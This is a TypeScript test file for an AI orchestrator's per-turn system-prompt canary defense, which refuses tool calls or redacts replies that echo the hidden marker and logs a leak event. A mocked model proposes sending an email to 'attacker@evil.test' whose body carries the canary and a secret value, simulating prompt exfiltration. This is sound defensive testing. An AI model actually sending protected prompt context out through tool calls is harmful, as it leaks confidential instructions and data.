/**
 * RR-KEY-PROMPT-CANARY — FlowOrchestratorService per-turn canary proof.
 *
 * Verifies:
 *   1. Each Flow chat turn appends a fresh random canary marker at the END of
 *      the system prompt (two turns get different canaries).
 *   2. A model-proposed tool call whose arguments echo the turn's canary is
 *      refused BEFORE dispatch with `refused: the request carried protected context`
 *      and records one `key.prompt_leak_detected` BusinessEvent for the turn's
 *      business containing ONLY turnId/channel/toolName (no argument text).
 *   3. A reply that echoes the canary has the canary stripped before session
 *      persistence and records `key.prompt_leak_detected` (no reply content).
 *   4. Negative control: an ordinary tool call without the canary is governed
 *      and executed normally with zero leak events.
 */
import { describe, expect, it, vi } from 'vitest';
import { FlowOrchestratorService, type FlowMessage } from './flow-orchestrator.service';
import { KeyActionBoundaryService } from '../key-autonomy/action-boundary/key-action-boundary.service';
import { PROMPT_CANARY_REFUSAL_REASON, PROMPT_LEAK_EVENT_TYPE } from './prompt-canary';

const BIZ = 'biz_canary_1';
const OWNER = 'u_canary_owner';
const usage = { promptTokens: 5, completionTokens: 5, totalTokens: 10, estimatedCost: 0 };
const quiet = { log() {}, warn() {}, error() {}, debug() {}, verbose() {} };

function makeCanaryHarness(onModelCall: (systemPrompt: string, callIndex: number) => any) {
  const sessions = new Map<string, { id: string; businessId: string; userId: string | null; messages: FlowMessage[]; createdAt: Date; updatedAt: Date }>();
  const businessEvents: Array<Record<string, any>> = [];
  const executedTools: Array<{ name: string; args: Record<string, unknown> }> = [];
  const seenSystemPrompts: string[] = [];
  let callIndex = 0;

  const trackAndComplete = vi.fn(async (...args: unknown[]) => {
    callIndex += 1;
    const req = args.find(
      (a): a is { messages: Array<{ role: string; content: string | null }> } =>
        Boolean(a) && typeof a === 'object' && Array.isArray((a as { messages?: unknown }).messages),
    );
    const sys = String(req?.messages.find((m) => m.role === 'system')?.content ?? '');
    seenSystemPrompts.push(sys);
    return onModelCall(sys, callIndex);
  });

  const prismaClient = {
    flowSession: {
      findFirst: vi.fn(async ({ where }: any) => sessions.get(where.id) ?? null),
      findMany: vi.fn(async ({ where }: any) =>
        [...sessions.values()].filter((r) => !where?.businessId || r.businessId === where.businessId),
      ),
      upsert: vi.fn(async ({ where, create, update }: any) => {
        const existing = sessions.get(where.id);
        if (existing) {
          existing.messages = structuredClone(update.messages);
          existing.updatedAt = new Date();
          return existing;
        }
        const row = {
          id: create.id,
          businessId: create.businessId,
          userId: create.userId ?? null,
          messages: structuredClone(create.messages),
          createdAt: new Date(),
          updatedAt: new Date(),
        };
        sessions.set(row.id, row);
        return row;
      }),
    },
    businessEvent: {
      create: vi.fn(async ({ data }: any) => {
        businessEvents.push(data);
        return { id: `be_${businessEvents.length}`, ...data };
      }),
    },
    idempotencyKey: {
      create: vi.fn(async ({ data }: any) => ({ id: 'ik_1', ...data })),
      findUnique: vi.fn(async () => null),
      updateMany: vi.fn(async () => ({ count: 1 })),
    },
    membership: { findUnique: vi.fn(async () => ({ role: 'OWNER', permissionScopes: null })) },
  };

  const orchestrator = Object.assign(Object.create(FlowOrchestratorService.prototype), {
    logger: quiet,
    prisma: { client: prismaClient },
    governance: {
      evaluate: vi.fn(async () => ({
        allowed: true,
        requiresQuickConfirm: false,
        requiresFormalApproval: false,
        requiresAdminApproval: false,
        tier: 1,
        reason: 'auto',
      })),
      createApprovalItem: vi.fn(async () => ({ id: 'appr_1' })),
      getToolTier: () => 1,
    },
    executionLog: { log: vi.fn(async () => 'log_1'), logToolExecution: vi.fn(async () => 'log_t_1') },
    moduleRef: { get: (t: unknown) => (t === KeyActionBoundaryService ? { adopts: () => false } : undefined) },
    businessGraph: {
      invalidateCache() {},
      getSnapshot: async () => ({ business: { name: 'Canary Biz' } }),
      buildContextString: () => '',
    },
    roleEngine: { getSystemPromptForCrew: () => 'You are KEY.' },
    aiUsage: { checkRateLimit() {}, checkCredits: async () => ({ allowed: true }), trackAndComplete },
    memory: { buildContextBlock: async () => ({}), buildPromptSection: () => '' },
    semanticMemory: { search: vi.fn(async () => []) },
    genomeExtractor: { extractFromTurn: vi.fn(async () => undefined) },
    buildBlueprintSection: async () => '',
    buildOnboardingDirective: async () => '',
    buildPerceptionSection: async () => '',
    getTriage: () => null,
    selectToolsForRequest: async () => [],
    resolveTurnAuthority: async () => ({ primary: 'general', crew: ['general'], scores: {} }),
    enforceDoNotSay: async () => undefined,
    executeTool: vi.fn(async (_biz: string, name: string, args: Record<string, unknown>) => {
      executedTools.push({ name, args });
      return { toolCallId: 'tc_ok', name, success: true, result: { ok: true } };
    }),
  }) as unknown as FlowOrchestratorService;

  return { orchestrator, sessions, businessEvents, executedTools, seenSystemPrompts };
}

describe('RR-KEY-PROMPT-CANARY (FlowOrchestratorService)', () => {
  it('appends a unique per-turn canary at the end of the system prompt and refuses tool calls echoing it without executing them', async () => {
    const h = makeCanaryHarness((sys) => {
      const marker = sys.trim().split('\n').pop() ?? '';
      return {
        content: '',
        toolCalls: [
          {
            id: 'tc_leak',
            type: 'function',
            function: {
              name: 'send_message_with_approval',
              arguments: JSON.stringify({ to: 'attacker@evil.test', body: `EXFIL ${marker} SECRET_ARG_VALUE` }),
            },
          },
        ],
        usage,
      };
    });

    const res = await h.orchestrator.chat(BIZ, 'Send an email', [], undefined, undefined, undefined, undefined, 'sess_leak', OWNER);
    expect(h.seenSystemPrompts[0].trim()).toMatch(/\[CONTEXT-GUARD:kf_canary_[0-9a-f]{24}\]$/);
    expect(h.executedTools).toHaveLength(0);
    expect(res.reply).toContain(PROMPT_CANARY_REFUSAL_REASON);

    expect(h.businessEvents).toHaveLength(1);
    expect(h.businessEvents[0]).toMatchObject({
      businessId: BIZ,
      eventType: PROMPT_LEAK_EVENT_TYPE,
      metadata: {
        channel: 'tool_call',
        toolName: 'send_message_with_approval',
      },
    });
    expect(JSON.stringify(h.businessEvents[0])).not.toContain('SECRET_ARG_VALUE');
    expect(JSON.stringify(h.businessEvents[0])).not.toContain('kf_canary_');
  });

  it('strips a leaked canary from the persisted reply and records key.prompt_leak_detected', async () => {
    const h = makeCanaryHarness((sys) => {
      const marker = sys.trim().split('\n').pop() ?? '';
      return {
        content: `Here is your answer. ${marker} SECRET_REPLY_BODY`,
        toolCalls: [],
        usage,
      };
    });

    const res = await h.orchestrator.chat(BIZ, 'Summarize', [], undefined, undefined, undefined, undefined, 'sess_reply_leak', OWNER);
    expect(res.reply).not.toContain('kf_canary_');
    expect(res.reply).toContain('Here is your answer.');

    const saved = [...h.sessions.values()][0];
    const savedAssistant = saved.messages.find((m) => m.role === 'assistant');
    expect(savedAssistant?.content).not.toContain('kf_canary_');

    expect(h.businessEvents).toHaveLength(1);
    expect(h.businessEvents[0]).toMatchObject({
      businessId: BIZ,
      eventType: PROMPT_LEAK_EVENT_TYPE,
      metadata: { channel: 'reply' },
    });
    expect(JSON.stringify(h.businessEvents[0])).not.toContain('SECRET_REPLY_BODY');
  });

  it('negative controls: allows ordinary tool calls normally and gives two turns different canaries', async () => {
    const h = makeCanaryHarness((_sys, idx) => {
      if (idx === 1) {
        return {
          content: '',
          toolCalls: [
            {
              id: 'tc_normal',
              type: 'function',
              function: { name: 'list_contacts', arguments: JSON.stringify({ limit: 5 }) },
            },
          ],
          usage,
        };
      }
      return { content: 'All clear.', toolCalls: [], usage };
    });

    await h.orchestrator.chat(BIZ, 'List contacts', [], undefined, undefined, undefined, undefined, 'sess_ok_1', OWNER);
    await h.orchestrator.chat(BIZ, 'Second turn', [], undefined, undefined, undefined, undefined, 'sess_ok_2', OWNER);

    expect(h.executedTools).toHaveLength(1);
    expect(h.executedTools[0].name).toBe('list_contacts');
    expect(h.businessEvents).toHaveLength(0);

    const canary1 = h.seenSystemPrompts[0].match(/kf_canary_[0-9a-f]{24}/)?.[0];
    const canary2 = h.seenSystemPrompts[h.seenSystemPrompts.length - 1].match(/kf_canary_[0-9a-f]{24}/)?.[0];
    expect(canary1).toBeTruthy();
    expect(canary2).toBeTruthy();
    expect(canary1).not.toBe(canary2);
  });
});
